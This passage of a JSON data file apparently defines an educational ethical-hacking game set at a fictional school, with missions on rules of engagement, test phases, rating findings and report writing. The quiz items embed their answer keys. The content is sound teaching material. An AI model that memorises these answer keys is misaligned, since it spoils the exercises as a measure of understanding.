      "q": "What does she do straight away?",
      "opts": [
       "Keep using it to collect more proof",
       "Share it with friends",
       "Stop and tell the emergency contact immediately",
       "Wait until the final report in two weeks"
      ],
      "ans": 2,
      "bad": {
       "0": "Never keep exploiting a serious flaw.",
       "3": "Two weeks is too long while records are exposed."
      },
      "ok": "✅ A <b>serious flaw</b> is reported to the client <b>immediately</b>.",
      "on": "flaw",
      "fx": [
       {
        "o": "ec",
        "do": "pulse",
        "v": 2500
       }
      ],
      "pre": [
       {
        "o": "flaw",
        "do": "show"
       },
       {
        "o": "flaw",
        "do": "glow",
        "v": "#ef4444"
       }
      ]
     },
     {
      "k": "pick",
      "t": "Call the emergency contact",
      "sec": "roe",
      "say": "**Step 3.** Click the **Emergency contact** phone to report the flaw at once.",
      "on": "ec",
      "ok": "✅ The <b>emergency contact</b> is called and the client can protect the records.",
      "no": {
       "usb": "The USB drive is not a way to report anything.",
       "grades": "Do not copy data. Report the flaw."
      },
      "fx": [
       {
        "o": "ec",
        "do": "screen",
        "v": [
         "#g Calling...",
         "#w IT Manager",
         "#g Flaw reported ✔"
        ]
       },
       {
        "o": "ec",
        "do": "badge",
        "v": "☎ Reported",
        "c": "#16a34a"
       }
      ],
      "pre": [
       {
        "o": "flaw",
        "do": "show"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Choose how to treat data you see in the test",
      "sec": "roe",
      "say": "**Step 4.** Nadia saw real student names and grades. Click her **laptop**.",
      "q": "What is the right way to handle this data?",
      "opts": [
       "Copy it for the report",
       "Share it with the other testers on chat",
       "Post one example online",
       "Treat it as confidential, do not copy it, and hide it in screenshots"
      ],
      "ans": 3,
      "bad": {
       "0": "Real data must not leave the school.",
       "1": "Sharing it is a serious breach."
      },
      "ok": "✅ Real data is <b>confidential</b>. Mask it in screenshots and never copy it.",
      "on": "grades",
      "fx": [
       {
        "o": "grades",
        "do": "screen",
        "v": [
         "#y Student: ██████",
         "#y Grade: ██",
         "#g Masked in screenshots"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Fill in the rules card",
      "sec": "roe",
      "say": "**Step 5.** Click the **Tester's rules card** and complete it.",
      "fields": [
       {
        "id": "t",
        "l": "Tools",
        "opts": [
         "Any tool I find online",
         "Only tools approved by the client"
        ],
        "ans": 1,
        "hint": "Use only approved tools."
       },
       {
        "id": "h",
        "l": "Testing hours",
        "opts": [
         "During lessons",
         "Sat 02:00–05:00 (agreed)"
        ],
        "ans": 1,
        "hint": "Use the agreed hours."
       },
       {
        "id": "e",
        "l": "If something goes wrong",
        "opts": [
         "Call the emergency contact",
         "Hide it"
        ],
        "ans": 0,
        "hint": "Always call the emergency contact."
       },
       {
        "id": "d",
        "l": "Data",
        "opts": [
         "Copy everything",
         "Do not copy; mask in screenshots"
        ],
        "ans": 1,
        "hint": "Never copy real data."
       }
      ],
      "ok": "✅ The rules card has <b>approved tools</b>, <b>agreed hours</b>, an <b>emergency contact</b> and <b>safe data</b>.",
      "on": "rulecard",
      "fx": [
       {
        "o": "rulecard",
        "do": "screen",
        "v": [
         "#b RULES CARD",
         "#g Tools: approved only",
         "#g Hours: Sat 02:00-05:00",
         "#g Problem: call contact",
         "#g Data: do not copy"
        ]
       },
       {
        "o": "rulecard",
        "do": "badge",
        "v": "✔ Complete",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "pick",
      "t": "Spot the tester who breaks the rules",
      "sec": "mist",
      "say": "**Step 6.** One tester copied **real student data** to a USB drive. Click the **USB drive**.",
      "on": "usb",
      "ok": "✅ <b>Copying real data</b> breaks the rules. Show masked proof instead.",
      "no": {
       "grades": "This laptop only shows data; Nadia does not copy it.",
       "rogue": "Click the thing that holds the copied data."
      },
      "fx": [
       {
        "o": "usb",
        "do": "badge",
        "v": "✖ Real data copied",
        "c": "#dc2626"
       },
       {
        "o": "rogue",
        "do": "shake",
        "v": 900
       }
      ]
     },
     {
      "k": "choose",
      "t": "List what the Rules of Engagement cover",
      "sec": "roe",
      "say": "**Step 7.** Click the **Rules of Engagement** board.",
      "q": "Which list is the Rules of Engagement?",
      "opts": [
       "Names, ages, teams, scores",
       "Colours, shapes, sizes, speed",
       "Permission, Scope, Hours, Approved tools, Safe data",
       "Games, music, snacks, chat"
      ],
      "ans": 2,
      "bad": {
       "0": "Not a test rule list.",
       "1": "Those are not rules for a test."
      },
      "ok": "✅ <b>Permission</b>, <b>Scope</b>, <b>Hours</b>, <b>Approved tools</b> and <b>Safe data</b>.",
      "on": "roeb"
     },
     {
      "k": "order",
      "t": "Put the steps for a serious flaw in order",
      "sec": "roe",
      "say": "**Step 8.** Put the response to a serious flaw in the right order.",
      "items": [
       "Stop testing that flaw",
       "Call the emergency contact",
       "Keep masked proof (a screenshot)",
       "Continue only when the client agrees"
      ],
      "ok": "✅ Stop → call the contact → masked proof → continue only with agreement.",
      "ofx": [
       {
        "o": "flaw",
        "do": "shake",
        "v": 800
       },
       {
        "o": "ec",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "grades",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "gate",
        "do": "pulse",
        "v": 1500
       }
      ]
     }
    ]
   },
   "testPhases": {
    "title": "Phases of a Test",
    "q": "How does an ethical hacking test run?",
    "guide": "ethHack",
    "icon": "🧭",
    "tag": "GREENFIELD ACADEMY · FIVE PHASES",
    "h3": "Greenfield Academy — the five phases",
    "story": "**Nadia** follows five phases: **Planning**, **Reconnaissance**, **Scanning**, **Gaining Access** (only to prove it) and **Reporting**. The target is the school server at **203.0.113.10**.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · FIVE PHASES OF A TEST",
      "nolabel": true
     },
     {
      "t": "pad",
      "id": "st1",
      "x": -3.2,
      "z": 3.2,
      "r0": 0.9,
      "c": "#2563eb",
      "label": "Planning"
     },
     {
      "t": "pad",
      "id": "st2",
      "x": 3.2,
      "z": 3.2,
      "r0": 0.9,
      "c": "#0891b2",
      "label": "Recon"
     },
     {
      "t": "pad",
      "id": "st3",
      "x": -6.4,
      "z": 3.2,
      "r0": 0.9,
      "c": "#d97706",
      "label": "Scanning"
     },
     {
      "t": "pad",
      "id": "st4",
      "x": 6.4,
      "z": 3.2,
      "r0": 0.9,
      "c": "#dc2626",
      "label": "Gaining access"
     },
     {
      "t": "pad",
      "id": "st5",
      "x": 0.0,
      "z": 3.2,
      "r0": 0.9,
      "c": "#7c3aed",
      "label": "Reporting"
     },
     {
      "t": "pc",
      "id": "term",
      "x": -5.6,
      "z": -2.8,
      "label": "Nadia's tester terminal",
      "txt": [
       "#g nadia@testlab:~$",
       "#m recon <domain>",
       "#m scan <ip>"
      ],
      "stitle": "TESTER TERMINAL",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      },
      "mw": 1.7
     },
     {
      "t": "server",
      "id": "tgt",
      "x": 0.2,
      "z": -3.6,
      "label": "School server 203.0.113.10",
      "s": 1.1
     },
     {
      "t": "monitor",
      "id": "admin",
      "x": 4.0,
      "z": -3.0,
      "w": 2.6,
      "label": "Admin panel login",
      "txt": [
       "#b ADMIN PANEL",
       "#w user: admin",
       "#w pass: admin",
       "#g ▶ Login accepted"
      ],
      "stitle": "ADMIN PANEL",
      "theme": {
       "bg": "#0b1220",
       "bar": "#1d4ed8"
      }
     },
     {
      "t": "letter",
      "id": "plan",
      "x": -2.4,
      "z": -0.4,
      "label": "Authorization letter",
      "txt": "AUTHORIZATION LETTER\nClient: the school\nScope: the web server only\nDates agreed\nSigned by the Principal",
      "w": 1.6,
      "h": 2.1
     },
     {
      "t": "globe",
      "id": "pub",
      "x": 7.0,
      "z": -4.0,
      "label": "Public information",
      "s": 0.9
     },
     {
      "t": "camera",
      "id": "shot",
      "x": 5.6,
      "z": 0.8,
      "label": "Screenshot camera (safe proof)"
     },
     {
      "t": "doc",
      "id": "rep",
      "x": 7.2,
      "z": 1.4,
      "label": "Report",
      "hc": "#7c3aed",
      "txt": "REPORT\nFindings, risk levels and how to fix each one.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -3.0,
      "z": 1.2,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Nadia · tester",
      "r": 10
     }
    ],
    "missions": [
     {
      "k": "seq",
      "t": "Put the 5 phases in order",
      "sec": "phases",
      "say": "**Step 1.** Click the five **phase pads** in the order of a test: Planning, Reconnaissance, Scanning, Gaining Access, Reporting.",
      "on": [
       "st1",
       "st2",
       "st3",
       "st4",
       "st5"
      ],
      "ok": "✅ <b>Plan → Recon → Scan → Access → Report.</b> A test always starts with planning and permission.",
      "steps": [
       "Planning and permission",
       "Reconnaissance",
       "Scanning",
       "Gaining access (to prove)",
       "Reporting"
      ]
     },
     {
      "k": "choose",
      "t": "Say what happens in planning",
      "sec": "phases",
      "say": "**Step 2.** Click the **Authorization letter** (phase 1).",
      "q": "What happens in the Planning phase?",
      "opts": [
       "The report is sent",
       "The server is attacked",
       "Real data is copied",
       "Permission is given and the scope is set"
      ],
      "ans": 3,
      "bad": {
       "0": "Reporting is the last phase.",
       "1": "Planning comes first, before any test."
      },
      "ok": "✅ <b>Planning</b> gets written permission and sets the scope.",
      "on": "plan",
      "fx": [
       {
        "o": "st1",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "cmd",
      "t": "Collect public information (reconnaissance)",
      "sec": "phases",
      "say": "**Step 3.** Click Nadia's **terminal** and type  <b>recon greenfield.edu</b>.",
      "cmds": [
       {
        "accept": [
         "recon greenfield\\.edu",
         "recon greenfield.edu"
        ],
        "out": [
         "Public information for greenfield.edu",
         "#g Web server: 203.0.113.10",
         "#g Mail server: mail.greenfield.edu",
         "#g Staff names on website"
        ],
        "fx": [
         {
          "o": "pub",
          "do": "badge",
          "v": "Public info collected",
          "c": "#0891b2"
         },
         {
          "o": "st2",
          "do": "pulse",
          "v": 1500
         }
        ],
        "hint": "Type: recon greenfield.edu"
       }
      ],
      "ok": "✅ <b>Reconnaissance</b> collects <b>public</b> information only.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "term",
      "prompt": "nadia@testlab:~$",
      "on": "term"
     },
     {
      "k": "cmd",
      "t": "Scan the in-scope server only",
      "sec": "phases",
      "say": "**Step 4.** Type  <b>scan 203.0.113.10</b>  — the only address in the letter.",
      "cmds": [
       {
        "accept": [
         "scan 203\\.0\\.113\\.10",
         "scan 203.0.113.10"
        ],
        "out": [
         "Scanning 203.0.113.10 (in scope)",
         "#g 80/tcp  open  web",
         "#g 443/tcp open  web (secure)",
         "#r Admin panel: default password found"
        ],
        "fx": [
         {
          "o": "tgt",
          "do": "badge",
          "v": "Weakness found",
          "c": "#d97706"
         },
         {
          "o": "st3",
          "do": "pulse",
          "v": 1500
         },
         {
          "o": "admin",
          "do": "glow",
          "v": "#ef4444"
         }
        ],
        "hint": "Type: scan 203.0.113.10"
       }
      ],
      "ok": "✅ <b>Scanning</b> finds open ports and weaknesses on the <b>in-scope</b> server only.",
      "screen": "term",
      "prompt": "nadia@testlab:~$",
      "on": "term"
     },
     {
      "k": "choose",
      "t": "Keep safe proof after gaining access",
      "sec": "phases",
      "say": "**Step 5.** The default password opens the **Admin panel**. Click it. Nadia must prove it, not misuse it.",
      "q": "What does she keep as proof?",
      "opts": [
       "A screenshot of the login with private data hidden",
       "Nothing at all",
       "A copy of the whole student database",
       "The admin password in a message"
      ],
      "ans": 0,
      "bad": {
       "1": "Without proof the client cannot verify the finding.",
       "2": "Never copy real data."
      },
      "ok": "✅ Safe proof is a <b>screenshot with private data hidden</b>.",
      "on": "admin",
      "fx": [
       {
        "o": "st4",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "drag",
      "t": "Take the screenshot as proof",
      "sec": "phases",
      "say": "**Step 6.** Drag the **Screenshot camera** onto the **Admin panel** to take the proof.",
      "ok": "✅ Proof taken: the login is shown with <b>private data hidden</b>.",
      "fx": [
       {
        "o": "admin",
        "do": "screen",
        "v": [
         "#b ADMIN PANEL",
         "#w user: █████",
         "#w pass: █████",
         "#g Proof saved (masked)"
        ]
       },
       {
        "o": "admin",
        "do": "badge",
        "v": "📷 Masked proof",
        "c": "#16a34a"
       }
      ],
      "nope": "Drop the camera on the <b>Admin panel</b>.",
      "from": "shot",
      "to": "admin"
     },
     {
      "k": "choose",
      "t": "Say what the Reporting phase does",
      "sec": "phases",
      "say": "**Step 7.** Click the **Report**.",
      "q": "What does the Reporting phase do?",
      "opts": [
       "Explains what was found and how to fix it",
       "Hides the problems",
       "Deletes the evidence",
       "Attacks the server again"
      ],
      "ans": 0,
      "bad": {
       "2": "Evidence is kept.",
       "3": "Reporting explains; it does not attack."
      },
      "ok": "✅ <b>Reporting</b> explains what was found and how to fix it.",
      "on": "rep",
      "fx": [
       {
        "o": "st5",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "rep",
        "do": "badge",
        "v": "Report ready",
        "c": "#7c3aed"
       }
      ]
     },
     {
      "k": "pick",
      "t": "Which phase proves a weakness is real?",
      "sec": "phases",
      "say": "**Step 8.** Click the phase that is used **only to prove** that a weakness is real.",
      "on": "st4",
      "ok": "✅ <b>Gaining Access</b> is used only to <b>prove</b> the weakness — never to misuse it.",
      "no": {
       "st1": "Planning only gets permission.",
       "st2": "Recon collects public information.",
       "st3": "Scanning finds weaknesses.",
       "st5": "Reporting explains the result."
      }
     }
    ]
   },
   "findingsSev": {
    "title": "Rate the Findings",
    "q": "How serious is each finding, and how do we write it?",
    "guide": "hackReport",
    "icon": "⚖️",
    "tag": "GREENFIELD ACADEMY · FINDINGS",
    "h3": "Greenfield Academy — Nadia's findings",
    "story": "The test is finished. **Nadia** meets the **Principal** with six findings. The four most serious go on the fix list; two **Low** notes go to the appendix. Rate each one, then write a clear finding.",
    "env": {
     "floor": "#e3e8ee",
     "wall": "#d3dde9",
     "pat": "tile",
     "accent": "#7c3aed",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · TEST FINDINGS",
      "nolabel": true
     },
     {
      "t": "monitor",
      "id": "f1",
      "x": -7.0,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Finding 1",
      "txt": [
       "#w Anyone can read ALL",
       "#w student records by",
       "#w changing the web",
       "#w address (no login)"
      ],
      "stitle": "FINDING 1"
     },
     {
      "t": "monitor",
      "id": "f2",
      "x": -4.3,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Finding 2",
      "txt": [
       "#w Admin panel still",
       "#w uses admin / admin",
       "#w and is open to the",
       "#w internet"
      ],
      "stitle": "FINDING 2"
     },
     {
      "t": "monitor",
      "id": "f3",
      "x": -1.6,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Finding 3",
      "txt": [
       "#w Telnet port 23 is",
       "#w open: passwords",
       "#w travel in clear",
       "#w text"
      ],
      "stitle": "FINDING 3"
     },
     {
      "t": "monitor",
      "id": "f4",
      "x": 1.1,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Finding 4",
      "txt": [
       "#w Server software is",
       "#w old and has a",
       "#w known flaw"
      ],
      "stitle": "FINDING 4"
     },
     {
      "t": "monitor",
      "id": "f5",
      "x": 3.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Finding 5",
      "txt": [
       "#w Error pages show",
       "#w the server version",
       "#w number"
      ],
      "stitle": "FINDING 5"
     },
     {
      "t": "monitor",
      "id": "f6",
      "x": 6.5,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Finding 6",
      "txt": [
       "#w Old printer on an",
       "#w isolated network",
       "#w has old firmware"
      ],
      "stitle": "FINDING 6"
     },
     {
      "t": "board",
      "id": "sevb",
      "x": -5.8,
      "z": -1.2,
      "label": "Severity scale",
      "w": 3.4,
      "h": 2.1,
      "txt": [
       "#r CRITICAL · easy + huge harm",
       "#y HIGH · serious harm",
       "#b MEDIUM · needs more steps",
       "#g LOW · little harm"
      ],
      "stitle": "SEVERITY"
     },
     {
      "t": "board",
      "id": "t1",
      "x": -2.4,
      "z": 0.6,
      "label": "Title A",
      "w": 2.4,
      "h": 1.0,
      "txt": [
       "#w Website bad"
      ],
      "stitle": "TITLE A"
     },
     {
      "t": "board",
      "id": "t2",
      "x": 0.4,
      "z": 0.6,
      "label": "Title B",
      "w": 2.4,
      "h": 1.0,
      "txt": [
       "#w SQL Injection in the",
       "#w login page lets anyone",
       "#w read student records"
      ],
      "stitle": "TITLE B"
     },
     {
      "t": "board",
      "id": "t3",
      "x": 3.2,
      "z": 0.6,
      "label": "Title C",
      "w": 2.4,
      "h": 1.0,
      "txt": [
       "#w I think there might",
       "#w be a problem somewhere"
      ],
      "stitle": "TITLE C"
     },
     {
      "t": "monitor",
      "id": "rec",
      "x": 6.6,
      "z": -0.8,
      "w": 2.8,
      "label": "Finding record",
      "txt": [
       "#b FINDING RECORD",
       "#m Evidence: ____",
       "#m Impact: ____",
       "#m Fix: ____"
      ],
      "stitle": "RECORD"
     },
     {
      "t": "camera",
      "id": "shot",
      "x": 4.8,
      "z": 2.7,
      "label": "Screenshot + exact steps"
     },
     {
      "t": "board",
      "id": "e1",
      "x": -6.4,
      "z": 3.4,
      "label": "Title",
      "w": 1.8,
      "h": 0.9,
      "txt": [
       "#b TITLE"
      ],
      "stitle": "PART"
     },
     {
      "t": "board",
      "id": "e2",
      "x": -4.2,
      "z": 3.4,
      "label": "Evidence",
      "w": 1.8,
      "h": 0.9,
      "txt": [
       "#b EVIDENCE"
      ],
      "stitle": "PART"
     },
     {
      "t": "board",
      "id": "e3",
      "x": -2.0,
      "z": 3.4,
      "label": "Impact",
      "w": 1.8,
      "h": 0.9,
      "txt": [
       "#b IMPACT"
      ],
      "stitle": "PART"
     },
     {
      "t": "board",
      "id": "e4",
      "x": 0.2,
      "z": 3.4,
      "label": "Recommended fix",
      "w": 1.8,
      "h": 0.9,
      "txt": [
       "#b FIX"
      ],
      "stitle": "PART"
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -3.2,
      "z": -3.6,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Nadia · tester",
      "r": 20
     },
     {
      "t": "person",
      "id": "prin",
      "x": 2.2,
      "z": -3.6,
      "c": "#1e293b",
      "style": "ghutra",
      "label": "Principal (reads the summary)",
      "r": -20
     }
    ],
    "missions": [
     {
      "k": "sort",
      "t": "Rate 6 findings: Critical, High, Medium or Low",
      "sec": "sev",
      "say": "**Step 1.** Click each **finding** on the wall and rate it. Think about **how easy** it is to use and **how much harm** it could cause.",
      "buckets": [
       {
        "l": "Critical",
        "c": "#dc2626"
       },
       {
        "l": "High",
        "c": "#ea580c"
       },
       {
        "l": "Medium",
        "c": "#2563eb"
       },
       {
        "l": "Low",
        "c": "#16a34a"
       }
      ],
      "items": [
       {
        "o": "f1",
        "txt": "Anyone can read all student records by changing the web address.",
        "b": 0,
        "why": "Easy to do and a huge impact."
       },
       {
        "o": "f2",
        "txt": "The admin panel still uses admin / admin and is open to the internet.",
        "b": 0,
        "why": "Full control for any attacker."
       },
       {
        "o": "f3",
        "txt": "Telnet port 23 is open: passwords travel in clear text.",
        "b": 1,
        "why": "Passwords can be stolen; serious harm."
       },
       {
        "o": "f4",
        "txt": "Server software is old and has a known flaw.",
        "b": 2,
        "why": "Needs more steps to use, but must be patched."
       },
       {
        "o": "f5",
        "txt": "Error pages show the server version number.",
        "b": 3,
        "why": "Helps an attacker a little."
       },
       {
        "o": "f6",
        "txt": "An old printer on an isolated network has old firmware.",
        "b": 3,
        "why": "Very hard to reach."
       }
      ],
      "ok": "✅ Severity depends on <b>how easy</b> the weakness is to use and <b>how much harm</b> it could cause.",
      "fx": [
       {
        "o": "f1",
        "do": "badge",
        "v": "CRITICAL",
        "c": "#dc2626"
       },
       {
        "o": "f2",
        "do": "badge",
        "v": "CRITICAL",
        "c": "#dc2626"
       },
       {
        "o": "f3",
        "do": "badge",
        "v": "HIGH",
        "c": "#ea580c"
       },
       {
        "o": "f4",
        "do": "badge",
        "v": "MEDIUM",
        "c": "#2563eb"
       },
       {
        "o": "f5",
        "do": "badge",
        "v": "LOW",
        "c": "#16a34a"
       },
       {
        "o": "f6",
        "do": "badge",
        "v": "LOW",
        "c": "#16a34a"
       }
      ],
      "hint": "Easy + big harm = Critical."
     },
     {
      "k": "choose",
      "t": "Say what severity depends on",
      "sec": "sev",
      "say": "**Step 2.** Click the **Severity scale**.",
      "q": "What does severity depend on?",
      "opts": [
       "How long the title is",
       "How easy the weakness is to use and how much harm it could cause",
       "The tester's mood",
       "The colour of the screen"
      ],
      "ans": 1,
      "bad": {
       "0": "Length does not matter.",
       "3": "Colour has nothing to do with it."
      },
      "ok": "✅ <b>Easy to use + big harm</b> means a higher severity.",
      "on": "sevb"
     },
     {
      "k": "pick",
      "t": "Choose the best finding title",
      "sec": "find",
      "say": "**Step 3.** A title names the **weakness**, the **place** and the **effect**. Click the **best title** (A, B or C).",
      "on": "t2",
      "ok": "✅ <b>\"SQL Injection in the login page lets anyone read student records\"</b> names the weakness, the place and the effect.",
      "no": {
       "t1": "\"Website bad\" is too vague. The reader learns nothing.",
       "t3": "Too unsure. A finding states what was proven."
      },
      "fx": [
       {
        "o": "t2",
        "do": "badge",
        "v": "✔ Clear title",
        "c": "#16a34a"
       },
       {
        "o": "t1",
        "do": "badge",
        "v": "✖ Vague",
        "c": "#dc2626"
       },
       {
        "o": "t3",
        "do": "badge",
        "v": "✖ Unsure",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "seq",
      "t": "Write a finding in the right order",
      "sec": "find",
      "say": "**Step 4.** Click the four parts of a finding in order: Title, Evidence, Impact, Recommended fix.",
      "on": [
       "e1",
       "e2",
       "e3",
       "e4"
      ],
      "ok": "✅ <b>Title → Evidence → Impact → Fix.</b>",
      "steps": [
       "Title",
       "Evidence",
       "Impact",
       "Recommended fix"
      ]
     },
     {
      "k": "drag",
      "t": "Attach the evidence",
      "sec": "find",
      "say": "**Step 5.** Evidence is a screenshot and the exact steps. Drag the **Screenshot camera** onto the **Finding record**.",
      "ok": "✅ Evidence attached: a <b>screenshot</b> and the <b>exact steps</b>, so anyone can repeat it.",
      "fx": [
       {
        "o": "rec",
        "do": "screen",
        "v": [
         "#b FINDING RECORD",
         "#g Evidence: screenshot + steps",
         "#m Impact: ____",
         "#m Fix: ____"
        ]
       },
       {
        "o": "rec",
        "do": "badge",
        "v": "📎 Evidence",
        "c": "#16a34a"
       }
      ],
      "nope": "Drop the camera on the <b>Finding record</b>.",
      "from": "shot",
      "to": "rec"
     },
     {
      "k": "form",
      "t": "Complete the finding record",
      "sec": "find",
      "say": "**Step 6.** Click the **Finding record** and finish all three lines for the SQL Injection finding.",
      "fields": [
       {
        "id": "e",
        "l": "Evidence",
        "opts": [
         "A screenshot and the exact steps",
         "A friend told me",
         "Nothing"
        ],
        "ans": 0,
        "hint": "Evidence must be repeatable."
       },
       {
        "id": "i",
        "l": "Impact",
        "opts": [
         "Unknown",
         "Student records could be read and changed",
         "It looks ugly"
        ],
        "ans": 1,
        "hint": "Say what an attacker could do."
       },
       {
        "id": "f",
        "l": "Recommended fix",
        "opts": [
         "Delete the website",
         "Use parameterised queries and check all input",
         "Hope nobody notices"
        ],
        "ans": 1,
        "hint": "Give a practical fix."
       }
      ],
      "ok": "✅ The record has <b>evidence</b>, <b>impact</b> and a <b>practical fix</b>.",
      "on": "rec",
      "fx": [
       {
        "o": "rec",
        "do": "screen",
        "v": [
         "#b FINDING RECORD",
         "#g Evidence: screenshot + steps",
         "#g Impact: records read/changed",
         "#g Fix: parameterised queries"
        ]
       },
       {
        "o": "rec",
        "do": "badge",
        "v": "✔ Complete",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Know who reads the Executive Summary",
      "sec": "rep",
      "say": "**Step 7.** Click the **Principal**.",
      "q": "Who reads the Executive Summary?",
      "opts": [
       "Managers who are not technical, so use plain language",
       "Only the printer",
       "Nobody",
       "Only other hackers"
      ],
      "ans": 0,
      "bad": {
       "2": "Managers decide the budget and need it.",
       "3": "Hackers read the technical part."
      },
      "ok": "✅ Managers are not technical, so the summary uses <b>plain language</b>.",
      "on": "prin"
     },
     {
      "k": "choose",
      "t": "Explain why the printer finding is Low",
      "sec": "sev",
      "say": "**Step 8.** Click **Finding 6** (the old printer).",
      "q": "Why is this finding Low?",
      "opts": [
       "Because it is old",
       "It is on an isolated network and very hard to reach",
       "Because it is quiet",
       "Printers are never important"
      ],
      "ans": 1,
      "bad": {
       "0": "Old software can be serious when reachable.",
       "3": "The rating depends on ease and harm."
      },
      "ok": "✅ <b>Very hard to reach</b> and little harm = <b>Low</b>.",
      "on": "f6"
     }
    ]
   },
   "reportBuild": {
    "title": "Build the Report",
    "q": "What does a good report contain?",
    "guide": "hackReport",
    "icon": "📄",
    "tag": "GREENFIELD ACADEMY · THE REPORT",
    "h3": "Greenfield Academy — building the report",
    "story": "**Nadia** builds the report for Greenfield Academy: five parts in the right order, a plain **Executive Summary**, safe contents, and **confidential** delivery to the named client contact.",
    "env": {
     "floor": "#e3e8ee",
     "wall": "#d3dde9",
     "pat": "tile",
     "accent": "#7c3aed",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · BUILDING THE REPORT",
      "nolabel": true
     },
     {
      "t": "doc",
      "id": "s1",
      "x": -0.4,
      "z": -3.4,
      "label": "Executive Summary",
      "hc": "#7c3aed",
      "txt": "Executive Summary\nA plain overview for managers.",
      "w": 1.5,
      "h": 2.0
     },
     {
      "t": "doc",
      "id": "s2",
      "x": 5.6,
      "z": -3.4,
      "label": "Scope and Method",
      "hc": "#0891b2",
      "txt": "Scope and Method\nWhat was tested and how.",
      "w": 1.5,
      "h": 2.0
     },
     {
      "t": "doc",
      "id": "s3",
      "x": -6.4,
      "z": -3.4,
      "label": "Findings",
      "hc": "#dc2626",
      "txt": "Findings\nHighest severity first.",
      "w": 1.5,
      "h": 2.0
     },
     {
      "t": "doc",
      "id": "s4",
      "x": 2.6,
      "z": -2.6,
      "label": "Fixes",
      "hc": "#16a34a",
      "txt": "Fixes\nRecommendations and fixes.",
      "w": 1.5,
      "h": 2.0
     },
     {
      "t": "doc",
      "id": "s5",
      "x": -3.4,
      "z": -2.6,
      "label": "Conclusion",
      "hc": "#475569",
      "txt": "Conclusion and Appendix\nCommands, dates and tools.",
      "w": 1.5,
      "h": 2.0
     },
     {
      "t": "folder",
      "id": "report",
      "x": -0.4,
      "z": 0.8,
      "c": "#7c3aed",
      "label": "The report",
      "s": 1.6
     },
     {
      "t": "lock",
      "id": "lk",
      "x": -3.6,
      "z": 1.2,
      "c": "#fbbf24",
      "label": "Padlock",
      "s": 1.4
     },
     {
      "t": "person",
      "id": "prin",
      "x": 3.4,
      "z": 0.2,
      "c": "#1e293b",
      "style": "ghutra",
      "label": "Principal (contact)",
      "r": -20
     },
     {
      "t": "person",
      "id": "teach",
      "x": 6.8,
      "z": 0.6,
      "c": "#2563eb",
      "style": "suit",
      "label": "Teacher",
      "r": -40
     },
     {
      "t": "globe",
      "id": "soc",
      "x": 7.4,
      "z": -3.4,
      "label": "Social media",
      "s": 0.8,
      "c": "#2563eb"
     },
     {
      "t": "doc",
      "id": "i1",
      "x": -7.0,
      "z": 0.2,
      "label": "Masked screenshot",
      "hc": "#16a34a",
      "txt": "Screenshot\nPrivate data is hidden (masked).",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "i2",
      "x": -7.0,
      "z": 2.6,
      "label": "Fix steps",
      "hc": "#16a34a",
      "txt": "Fix steps\nStep-by-step fix for each finding.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "i3",
      "x": -5.2,
      "z": 3.8,
      "label": "Date and tools",
      "hc": "#16a34a",
      "txt": "Date, time and tools\nUsed in the test.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "o1",
      "x": 0.0,
      "z": 3.8,
      "label": "Real passwords",
      "hc": "#dc2626",
      "txt": "Real passwords\nStudent passwords written in the report.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "o2",
      "x": 2.4,
      "z": 3.8,
      "label": "Blame note",
      "hc": "#dc2626",
      "txt": "Blame note\nBlaming the IT teacher by name.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "o3",
      "x": 4.8,
      "z": 3.8,
      "label": "Jokes",
      "hc": "#dc2626",
      "txt": "Jokes\nJokes about the findings.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "sign",
      "id": "conf",
      "x": 0,
      "z": -6.3,
      "y0": 4.6,
      "w": 3.4,
      "h": 0.8,
      "txt0": "CONFIDENTIAL",
      "c": "#7f1d1d",
      "bd": "#ef4444",
      "nolabel": false,
      "label": "Confidential"
     }
    ],
    "missions": [
     {
      "k": "seq",
      "t": "Put the 5 report sections in order",
      "sec": "rep",
